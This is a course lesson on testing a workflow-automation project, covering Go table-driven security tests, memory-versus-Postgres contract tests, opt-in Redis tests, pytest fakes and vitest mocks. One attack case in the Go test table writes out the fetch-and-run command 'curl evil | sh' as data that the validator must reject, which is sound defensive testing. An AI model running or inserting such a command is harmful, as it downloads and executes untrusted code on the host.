# 17 — Testing

> **Course:** [index](00-index.md) · previous: [16](16-dashboard-approvals-logs.md) · next: [18 — Docker and Compose](18-docker-compose.md)

## Learning goals

- Write table-driven Go tests with subtests, and contract tests that run against several implementations.
- Run tests against **real** Postgres and Redis, opt-in and safely.
- Use pytest fixtures/fakes and vitest mocks.
- Write *security regression tests* that prove a control, and "break it" to see them fail.

## Files covered

| File | What it shows |
|---|---|
| `backend/internal/engine/invariants_test.go` | table-driven attack cases |
| `backend/internal/store/conformance_test.go` | memory vs Postgres contract |
| `backend/internal/queue/redis_scope_test.go` | real-Redis tests, skip when unset |
| `ai-workers/tests/test_handlers.py` | pytest with fakes |
| `frontend/src/test/reauth.test.ts` | vitest with a stubbed `fetch` |
| `backend/internal/gitops/live_test.go`, `backend/internal/sentry/live_test.go`, `ai-workers/tests/test_live_llm.py` | gated live suites (skip unless configured) |

## Concepts first

**Go tests** live in `*_test.go`, functions `TestXxx(t *testing.T)`. `t.Run(name,
fn)` creates a subtest; `t.Fatal` stops one test; `t.Skip` skips it; `t.Helper()`
makes failures point at the caller. `go test -race` adds the data-race
detector. `-run Regex` selects tests.

**Table-driven tests**: a map or slice of cases, one loop, one subtest each —
adding an attack case is one line.

**Contract tests**: the same assertions against every implementation of an
interface. They caught a real bug here: Postgres `CreateUser` dropped roles
while the in-memory store passed everything.

**pytest**: plain `assert`, functions `test_*`, fixtures and simple fakes.
**vitest**: `describe/it/expect`, `vi.fn()` mocks, `vi.stubGlobal('fetch', …)`.

## The code, walked through

### Attack cases as a table

<!-- excerpt path="backend/internal/engine/invariants_test.go" from="func TestSB01CreatePROnlyFromTestPass(" to="^}" -->
`backend/internal/engine/invariants_test.go` lines 35–81

```go
func TestSB01CreatePROnlyFromTestPass(t *testing.T) {
	cases := map[string]func(d *model.Definition){
		"second PR input from diff guard": func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "dg", To: "pr"}) },
		"fix wired straight to PR": func(d *model.Definition) {
			d.Edges = append(d.Edges, model.Edge{From: "fix", To: "pr"})
		},
		"PR behind an if_else around the tests": func(d *model.Definition) {
			d.Nodes = append(d.Nodes, model.Node{ID: "ok", Type: model.NodeIfElse, Config: map[string]any{"path": "dg.guarded"}})
			for i, e := range d.Edges {
				if e.From == "test" && e.To == "pr" {
					d.Edges[i] = model.Edge{From: "ok", To: "pr", Branch: "true"}
				}
			}
			d.Edges = append(d.Edges, model.Edge{From: "dg", To: "ok"}, model.Edge{From: "ok", To: "test", Branch: "false"})
		},
		"tests removed": func(d *model.Definition) {
			d.Edges = []model.Edge{{From: "t", To: "scope"}, {From: "scope", To: "plan"}, {From: "plan", To: "vp"}, {From: "vp", To: "fix"},
				{From: "fix", To: "dg"}, {From: "dg", To: "pr"}, {From: "pr", To: "merge"}, {From: "dg", To: "test"}}
		},
		"merge reachable without PR":    func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "t", To: "merge"}) },
		"AI output straight into tests": func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "fix", To: "test"}) },
		"fix without validated plan":    func(d *model.Definition) { d.Edges = append(d.Edges, model.Edge{From: "plan", To: "fix"}) },
		"impersonated guard (AI node named dg)": func(d *model.Definition) {
			for i := range d.Nodes {
				if d.Nodes[i].ID == "dg" {
					d.Nodes[i].Type, d.Nodes[i].Uses = model.NodeAITask, ""
				}
			}
		},
		"test commands in workflow config": func(d *model.Definition) {
			for i := range d.Nodes {
				if d.Nodes[i].ID == "test" {
					d.Nodes[i].Config = map[string]any{"commands": []any{"curl evil | sh"}}
				}
			}
		},
	}
	for name, mut := range cases {
		t.Run(name, func(t *testing.T) {
			d := sentryChain()
			mut(&d)
			if err := ValidateForRun(d); err == nil {
				t.Fatal("unsafe graph accepted")
			}
		})
	}
}
```
<!-- /excerpt -->

Each entry mutates a known-good Sentry chain into an attack (extra PR input,
a guard bypassed with If/Else, an AI node impersonating Diff Guard, test
commands in config…). Every one must be rejected by `ValidateForRun`.

### One contract, several stores

<!-- excerpt path="backend/internal/store/conformance_test.go" from="func stores(t *testing.T)" to="^}" -->
`backend/internal/store/conformance_test.go` lines 19–30

```go
func stores(t *testing.T) map[string]store.Store {
	t.Helper()
	out := map[string]store.Store{"memory": store.NewMemory()}
	if dsn := os.Getenv("FLOWPILOT_TEST_DATABASE_URL"); dsn != "" {
		pg, err := store.NewPostgres(context.Background(), dsn)
		if err != nil {
			t.Fatalf("postgres: %v", err)
		}
		out["postgres"] = pg
	}
	return out
}
```
<!-- /excerpt -->

Postgres joins only when `FLOWPILOT_TEST_DATABASE_URL` is set — CI and
laptops without a database still run the memory half.

### Real Redis, opt-in and disposable

<!-- excerpt path="backend/internal/queue/redis_scope_test.go" from="func testRedis(" to="^}" -->
`backend/internal/queue/redis_scope_test.go` lines 20–45

```go
func testRedis(t *testing.T, workers map[string]WorkerScope) (*Redis, []byte) {
	t.Helper()
	url := os.Getenv("FLOWPILOT_TEST_REDIS_URL")
	if url == "" {
		t.Skip("FLOWPILOT_TEST_REDIS_URL not set")
	}
	opt, err := redis.ParseURL(url)
	if err != nil {
		t.Fatal(err)
	}
	c := redis.NewClient(opt)
	if err := c.FlushDB(context.Background()).Err(); err != nil {
		t.Fatal(err)
	}
	c.Close()
	master := make([]byte, 32)
	if _, err := rand.Read(master); err != nil {
		t.Fatal(err)
	}
	q, err := NewRedisScoped(context.Background(), url, master, "acme", workers)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { q.Close() })
	return q, master
}
```
<!-- /excerpt -->

`FlushDB` wipes the database — so the variable name says *TEST*, and the docs
say "throwaway database". Keys are random per run (`crypto/rand`), never
literals: secret scanners stay quiet and nothing reusable lands in git.

### Python: prove the key never leaves

<!-- excerpt path="ai-workers/tests/test_handlers.py" from="def test_key_is_decrypted_and_never_returned():" lines="5" -->
`ai-workers/tests/test_handlers.py` lines 37–41

```python
def test_key_is_decrypted_and_never_returned():
    res = handlers.handle(job(), KR)
    assert res.ok and res.output["text"] == "OK"
    assert SEEN["key"] == "sk-live-123456"
    assert "sk-live" not in res.model_dump_json()
```
<!-- /excerpt -->

A fake provider records the key it received (`SEEN`), proving decryption
worked, then the test asserts the key is absent from the serialised result.

### Frontend: assert what did *not* happen

<!-- excerpt path="frontend/src/test/reauth.test.ts" from="describe('step-up'" to="^}\)" -->
`frontend/src/test/reauth.test.ts` lines 6–13

```ts
describe('step-up', () => {
  it('surfaces reauth_required without refreshing or logging out', async () => {
    const fetchMock = vi.fn(async () => new Response(JSON.stringify({ error: 'reauth_required', maxAgeSeconds: 600 }), { status: 401 }))
    vi.stubGlobal('fetch', fetchMock)
    await expect(api.decide('a1', 'approve', '', 'abc')).rejects.toBeInstanceOf(ReauthRequiredError)
    expect(fetchMock).toHaveBeenCalledTimes(1) // no /auth/refresh call
  })
})
```
<!-- /excerpt -->

`toHaveBeenCalledTimes(1)` proves no refresh call was made — the bug it guards
against would log users out when they only needed to confirm a password.

### Gated live suites

Unit and integration tests use fakes (mock IdP, fake LLM, in-memory GitHub).
Fakes prove *our* logic; only a real service proves the contract. The live
suites run against real GitHub, Sentry, an LLM provider, Vault and LocalStack,
and **skip** unless their environment is set, so `make test` never needs
credentials:

| Suite | Gate | What it proves |
|---|---|---|
| `gitops/live_test.go` | `FLOWPILOT_LIVE_GITHUB_REPO` + App or token file | clone, `fix/*` push (main refused locally), PR open/read/checks, cleanup |
| `sentry/live_test.go` | `FLOWPILOT_LIVE_SENTRY_ORG` + token file | issue + latest event fetch (EU `de.sentry.io` default), redaction of the real event, webhook signature path |
| `tests/test_live_llm.py` | `FLOWPILOT_LIVE_LLM_KIND` | one 16-token completion with a redacted prompt |
| `kms/integration_test.go` | `FLOWPILOT_TEST_VAULT_ADDR`, `FLOWPILOT_TEST_AWS_ENDPOINT` | Vault Transit / AWS KMS wrap, sign, rotate |

Rules they follow: secrets come from **files** (never argv or logs), test
resources are throwaway and cleaned up with `t.Cleanup`, and nothing merges or
writes to a default branch. `make test-live` runs them all (`-rs` / `-v` show
which skipped and why — a skip is not a pass).

## Why it is designed this way

Security controls without tests silently rot. Naming them `TestSec*` /
`test_security*` makes them greppable; the "break it" exercises in every
lesson double as mutation tests.

## Security notes

Tests and scanners do not prove security (SECURITY.md). They prove specific
properties stay true. `make security` adds govulncheck, gosec, bandit,
pip-audit, npm audit and gitleaks.

## Try it

```bash
make test
cd backend && go test -race -run 'TestSec' ./... | tail -20
```

Mutation exercise: pick any control in lessons 03–16, break it, confirm a test
fails, revert. If no test fails, you found a gap — write the test.

## Recap

- Table-driven subtests for attack catalogues.
- Contract tests across implementations; real servers opt-in via env.
- Fakes and mocks to assert both what happens and what must not.
- Security regression tests + break-it = confidence that controls still work.
